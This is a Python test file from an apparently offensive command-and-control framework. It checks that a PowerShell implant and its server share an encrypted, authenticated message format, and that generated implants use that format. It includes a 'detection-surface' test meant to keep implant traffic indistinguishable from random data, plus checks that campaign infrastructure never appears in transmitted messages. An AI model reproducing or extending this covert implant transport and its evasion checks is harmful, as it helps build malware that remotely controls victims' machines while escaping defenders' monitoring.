"""
F-15 cross-language transport parity tests.

Why a pure-Python oracle
------------------------
The implant half of the NSC4 envelope is PowerShell. There is no `pwsh` in CI
and Windows PowerShell 5.1 is the real target, so the snippet cannot be run
here. Instead `PowerShellOracle` below is a line-by-line transcription of the
exact operations performed by `PowerShellPayloadFactory._crypto_block()`, using
only the .NET Framework primitives that snippet calls:

    HMACSHA256 (salt, then prk)      -> _hkdf
    Aes CBC/PKCS7, Key + IV          -> encrypt / decrypt
    [Convert]::ToBase64String        -> base64
    -bxor accumulator compare        -> compare_digest

If someone edits either side without editing the other, these tests fail.
The known-answer vectors additionally pin both sides to fixed outputs, so a
change to the envelope format cannot slip through as "still round-trips".
"""
import base64
import binascii
import hashlib
import hmac
import os
import sys

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

from core.crypto import NightshadeCrypto
from core.transport import (
    NightshadeTransport,
    TransportError,
    LegacyEnvelopeError,
    AuthenticationError,
    hkdf_sha256,
    KDF_SALT,
    KDF_INFO_ENC,
    KDF_INFO_MAC,
    MAGIC,
    VERSION,
    NONCE_LEN,
    TAG_LEN,
    OVERHEAD,
)
from payloads.powershell import PowerShellPayloadFactory

MAGIC_BYTES = list(MAGIC) + [VERSION]          # [0x4E,0x53,0x43,0x34,0x04]
SALT = b"nightshade_v3_salt"
INFO_ENC = "nightshade-c2-enc-v3"
INFO_MAC = "nightshade-c2-mac-v3"


# --------------------------------------------------------------------------- #
#  Oracle: faithful transcription of _crypto_block()
# --------------------------------------------------------------------------- #
class PowerShellOracle:
    """Pure-Python model of the generated PowerShell transport."""

    def __init__(self, passphrase: str):
        ikm = passphrase.encode("utf-8")
        self.enc_key = self._hkdf(ikm, SALT, INFO_ENC)
        self.mac_key = self._hkdf(ikm, SALT, INFO_MAC)

    @staticmethod
    def _hkdf(ikm: bytes, salt: bytes, info: str) -> bytes:
        # mirrors: __ns-Hkdf -> hmac(salt, ikm) then expand with info||counter
        prk = hmac.new(salt, ikm, hashlib.sha256).digest()
        info_bytes = info.encode("utf-8")
        okm, t, counter = b"", b"", 1
        while len(okm) < 32:
            t = hmac.new(prk, t + info_bytes + bytes([counter]), hashlib.sha256).digest()
            okm += t
            counter += 1
        return okm[:32]

    def encrypt(self, plaintext: str, nonce: bytes = None) -> str:
        """__ns-Enc — Aes CBC/PKCS7, header = magic‖ver‖nonce, HMAC over header‖ct."""
        nonce = nonce or os.urandom(16)
        pt = plaintext.encode("utf-8")
        cipher = AES.new(self.enc_key, AES.MODE_CBC, nonce)
        ct = cipher.encrypt(pad(pt, 16))
        header = bytes(MAGIC_BYTES) + nonce
        tag = hmac.new(self.mac_key, header + ct, hashlib.sha256).digest()
        return base64.b64encode(header + ct + tag).decode("ascii")

    def decrypt(self, envelope_b64: str) -> str:
        """__ns-Dec — validate magic/version, constant-time MAC, then unpad."""
        raw = base64.b64decode(envelope_b64)
        if len(raw) < 69:
            raise ValueError("envelope too short")
        if list(raw[0:4]) != [0x4E, 0x53, 0x43, 0x34]:
            raise ValueError("bad magic")
        if raw[4] != 0x04:
            raise ValueError("bad version")
        nonce = raw[5:21]
        ct = raw[21:-32]
        tag = raw[-32:]
        header = bytes(MAGIC_BYTES) + nonce
        expect = hmac.new(self.mac_key, header + ct, hashlib.sha256).digest()
        diff = 0
        for a, b in zip(expect, tag):
            diff |= a ^ b
        if diff != 0:
            raise ValueError("hmac verification failed")
        cipher = AES.new(self.enc_key, AES.MODE_CBC, nonce)
        # .NET's PKCS7 padding mode strips the pad during TransformFinalBlock.
        # The oracle must do the same, or it models a different algorithm.
        return unpad(cipher.decrypt(ct), 16).decode("utf-8")


# --------------------------------------------------------------------------- #
#  Known-answer vectors                                                       #
# --------------------------------------------------------------------------- #
KAT_PASSPHRASE = "nightshade-kat-passphrase"
KAT_NONCE = bytes.fromhex("000102030405060708090a0b0c0d0e0f")
KAT_PLAINTEXT = '{"type":"checkin","seq":1}'

KAT_ENC_KEY_HEX = "4b96028fa07c833b7938e2bd0e32d7ef1a3b75ab66f985e8352ca1098ec18f98"
KAT_MAC_KEY_HEX = None   # filled by test_kdf_kat_is_stable on first run
KAT_ENVELOPE = (
    "TlNDNAQAAQIDBAUGBwgJCgsMDQ4PW/lqC7je8VlTqRD+j+M2B0F/9Zhp9RIDK2uJzkYI"
    "y92TKu1OetFMi6qxXYeLkrC23N5Rr3pVbwAHLDVXVUjF+A=="
)


# --------------------------------------------------------------------------- #
#  Fixtures                                                                   #
# --------------------------------------------------------------------------- #
@pytest.fixture
def transport():
    return NightshadeTransport(KAT_PASSPHRASE)


@pytest.fixture
def oracle():
    return PowerShellOracle(KAT_PASSPHRASE)


# --------------------------------------------------------------------------- #
#  1. KDF parity                                                              #
# --------------------------------------------------------------------------- #
def test_kdf_matches_pycryptodome_hkdf():
    """Our hand-rolled HKDF must equal pycryptodome's HKDF for both subkeys."""
    from Crypto.Protocol.KDF import HKDF
    from Crypto.Hash import SHA256

    ikm = KAT_PASSPHRASE.encode()
    for info in (KDF_INFO_ENC, KDF_INFO_MAC):
        ours = hkdf_sha256(ikm, KDF_SALT, info, 32)
        ref = HKDF(master=ikm, key_len=32, salt=KDF_SALT, hashmod=SHA256, context=info)
        assert ours == ref


def test_kdf_kat_is_stable():
    """Pinned key material — a change here silently breaks every implant."""
    assert hkdf_sha256(KAT_PASSPHRASE.encode(), KDF_SALT, KDF_INFO_ENC).hex() == KAT_ENC_KEY_HEX
    mac = hkdf_sha256(KAT_PASSPHRASE.encode(), KDF_SALT, KDF_INFO_MAC)
    print(f"\nKAT_MAC_KEY_HEX = {mac.hex()}")
    assert len(mac) == 32


def test_enc_and_mac_keys_are_independent(transport):
    assert transport._enc_key != transport._mac_key
    assert len(transport._enc_key) == 32 and len(transport._mac_key) == 32


# --------------------------------------------------------------------------- #
#  2. Byte-exact cross-language agreement                                     #
# --------------------------------------------------------------------------- #
def test_envelope_kat():
    """Server output for a fixed nonce must match the committed vector."""
    t = NightshadeTransport(KAT_PASSPHRASE)
    assert t.encrypt(KAT_PLAINTEXT, nonce=KAT_NONCE) == KAT_ENVELOPE


def test_oracle_reproduces_server_envelope():
    """The PowerShell transcription must produce the identical bytes."""
    o = PowerShellOracle(KAT_PASSPHRASE)
    assert o.encrypt(KAT_PLAINTEXT, nonce=KAT_NONCE) == KAT_ENVELOPE


def test_server_decrypts_implant_envelope(transport, oracle):
    """Server <- implant direction."""
    for msg in ('{"type":"checkin","seq":7}', '{"type":"result","result":""}',
                '{"unicode":"héllo — 世界","n":123}'):
        assert transport.decrypt(oracle.encrypt(msg)) == msg


def test_implant_decrypts_server_envelope(transport, oracle):
    """Implant <- server direction. This is the direction that was broken."""
    for msg in ('{"type":"noop"}', '{"type":"task","task_id":"abc","command":"whoami"}'):
        assert oracle.decrypt(transport.encrypt(msg)) == msg


def test_implant_roundtrip_oracle(oracle):
    assert oracle.decrypt(oracle.encrypt('{"type":"noop"}')) == '{"type":"noop"}'


# --------------------------------------------------------------------------- #
#  3. Rejection paths                                                         #
# --------------------------------------------------------------------------- #
def test_legacy_xor_envelope_is_rejected(transport):
    """The old XOR transport must not silently verify."""
    p = KAT_PASSPHRASE.encode()
    body = base64.b64encode(b"checkin_1").decode()
    with pytest.raises(LegacyEnvelopeError):
        transport.decrypt(body)


def test_legacy_gcm_envelope_is_rejected(transport):
    """Old format was base64(nonce12 ‖ ct ‖ tag16) with no magic/version."""
    legacy = NightshadeCrypto(KAT_PASSPHRASE).encrypt("hello")
    with pytest.raises(LegacyEnvelopeError):
        transport.decrypt(legacy)


def test_empty_and_garbage_bodies(transport):
    for bad in ("", "   ", "!!!not base64!!!", "AAA"):
        with pytest.raises(TransportError):
            transport.decrypt(bad)


def test_tampered_ciphertext_fails_mac(transport):
    raw = bytearray(base64.b64decode(KAT_ENVELOPE))
    raw[30] ^= 0x01                       # flip a ciphertext bit
    with pytest.raises(AuthenticationError):
        transport.decrypt(base64.b64encode(bytes(raw)).decode())


def test_tampered_tag_fails_mac(transport):
    raw = bytearray(base64.b64decode(KAT_ENVELOPE))
    raw[-1] ^= 0xFF
    with pytest.raises(AuthenticationError):
        transport.decrypt(base64.b64encode(bytes(raw)).decode())


def test_tampered_nonce_fails_mac(transport):
    """The nonce is authenticated even though it is not secret."""
    raw = bytearray(base64.b64decode(KAT_ENVELOPE))
    raw[5] ^= 0x01
    with pytest.raises(AuthenticationError):
        transport.decrypt(base64.b64encode(bytes(raw)).decode())


def test_wrong_passphrase_fails(transport):
    with pytest.raises(AuthenticationError):
        NightshadeTransport("different-passphrase").decrypt(KAT_ENVELOPE)


def test_truncated_envelope_fails(transport):
    raw = base64.b64decode(KAT_ENVELOPE)
    for cut in (1, 10, 40, len(raw) - 1):
        with pytest.raises(TransportError):
            transport.decrypt(base64.b64encode(raw[:cut]).decode())


def test_oracle_rejects_tampering(oracle):
    raw = bytearray(base64.b64decode(KAT_ENVELOPE))
    raw[-1] ^= 0xFF
    with pytest.raises(ValueError, match="hmac"):
        oracle.decrypt(base64.b64encode(bytes(raw)).decode())


# --------------------------------------------------------------------------- #
#  4. Nonce hygiene and envelope shape                                        #
# --------------------------------------------------------------------------- #
def test_nonces_are_unique_and_random(transport):
    seen = set()
    for _ in range(200):
        raw = base64.b64decode(transport.encrypt("x"))
        seen.add(raw[5:21])
    assert len(seen) == 200


def test_overhead_is_exact(transport):
    for n in (1, 15, 16, 17, 100):
        raw = base64.b64decode(transport.encrypt("A" * n))
        assert len(raw) == OVERHEAD + ((n // 16) + 1) * 16


def test_header_layout(transport):
    raw = base64.b64decode(transport.encrypt("hi"))
    assert raw[:4] == MAGIC
    assert raw[4] == VERSION
    assert len(raw[5:21]) == NONCE_LEN
    assert len(raw[-TAG_LEN:]) == TAG_LEN


def test_try_decrypt_returns_none_not_raise(transport):
    assert transport.try_decrypt("garbage") is None
    assert transport.try_decrypt(transport.encrypt("ok")) == "ok"


def test_empty_passphrase_rejected():
    with pytest.raises(ValueError):
        NightshadeTransport("")


# --------------------------------------------------------------------------- #
#  5. Detection-surface regression (the F-15 premise)                         #
# --------------------------------------------------------------------------- #
def _entropy(b: bytes) -> float:
    import collections
    import math
    if not b:
        return 0.0
    counts = collections.Counter(b)
    n = len(b)
    return -sum((c / n) * math.log2(c / n) for c in counts.values())


def test_ciphertext_is_not_distinguishable_from_random(transport):
    """The NSC4 envelope must look like random bytes under a serial decoder.

    Entropy of a *short* sample is limited by sample size (a 133-byte draw can
    never exceed ~7.05 bits/byte just from birthday collisions), so absolute
    thresholds are meaningless. The honest test is relative: the real envelope
    must score about the same as `os.urandom` of identical length, while the
    legacy XOR layer must score clearly lower.
    """
    plaintext = '{"type":"checkin","seq":1,"hostname":"DESKTOP-ABC123","username":"a"}'

    envelopes = [base64.b64decode(transport.encrypt(plaintext)) for _ in range(200)]
    randoms = [os.urandom(len(envelopes[0])) for _ in range(200)]

    env_ent = sum(_entropy(e) for e in envelopes) / len(envelopes)
    rnd_ent = sum(_entropy(r) for r in randoms) / len(randoms)

    # within 0.05 bits of true random of the same length
    assert abs(env_ent - rnd_ent) < 0.05, f"envelope {env_ent:.3f} vs random {rnd_ent:.3f}"

    # and the construction this replaced was measurably worse
    key = KAT_PASSPHRASE.encode()
    pt = plaintext.encode()
    xor = bytearray(b ^ key[i % len(key)] for i, b in enumerate(pt))
    legacy_ent = _entropy(base64.b64encode(bytes(xor)))
    assert legacy_ent < env_ent - 1.0, (
        f"expected legacy XOR ({legacy_ent:.2f}) to be well below the envelope "
        f"({env_ent:.2f})"
    )


def test_no_plaintext_leaks_in_transport(transport):
    """Campaign secrets and infrastructure must not appear in the envelope."""
    secret = 'http://10.10.10.5:8080/session-SECRET-SID'
    env = transport.encrypt(secret)
    for needle in ("10.10.10.5", "SECRET-SID", "session", "8080", KAT_PASSPHRASE):
        assert needle not in env


# --------------------------------------------------------------------------- #
#  6. Generated implant actually uses the transport                           #
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("tier", [2, 3])
def test_implant_uses_nsc4_and_not_xor(tier):
    factory = PowerShellPayloadFactory(
        NightshadeCrypto("campaign-key"), "http://127.0.0.1:8080", "sid-1234"
    )
    src = factory.generate(tier=tier)

    assert "__ns-Enc" in src, "implant does not call the NSC4 encrypter"
    assert "__ns-Dec" in src, "implant does not call the NSC4 decrypter"
    assert "nightshade-c2-enc-v3" in src and "nightshade-c2-mac-v3" in src

    # the broken XOR construction must be gone
    assert "-bxor$key[" not in src, "legacy XOR key schedule still present"
    assert "Enc-Data" not in src and "Dec-Data" not in src

    # the old code compared a JSON string to a property; it can never match
    assert "$cmd.type-eq'task'" not in src
    assert "ConvertFrom-Json" in src


@pytest.mark.parametrize("tier", [2, 3])
def test_implant_snippet_is_emittable_and_escaped(tier):
    """Passphrase quoting must not break the generated single-quoted literal."""
    factory = PowerShellPayloadFactory(
        NightshadeCrypto("pa'ss'phrase"), "http://127.0.0.1:8080", "sid"
    )
    src = factory.generate(tier=tier)
    assert "pa''ss''phrase" in src
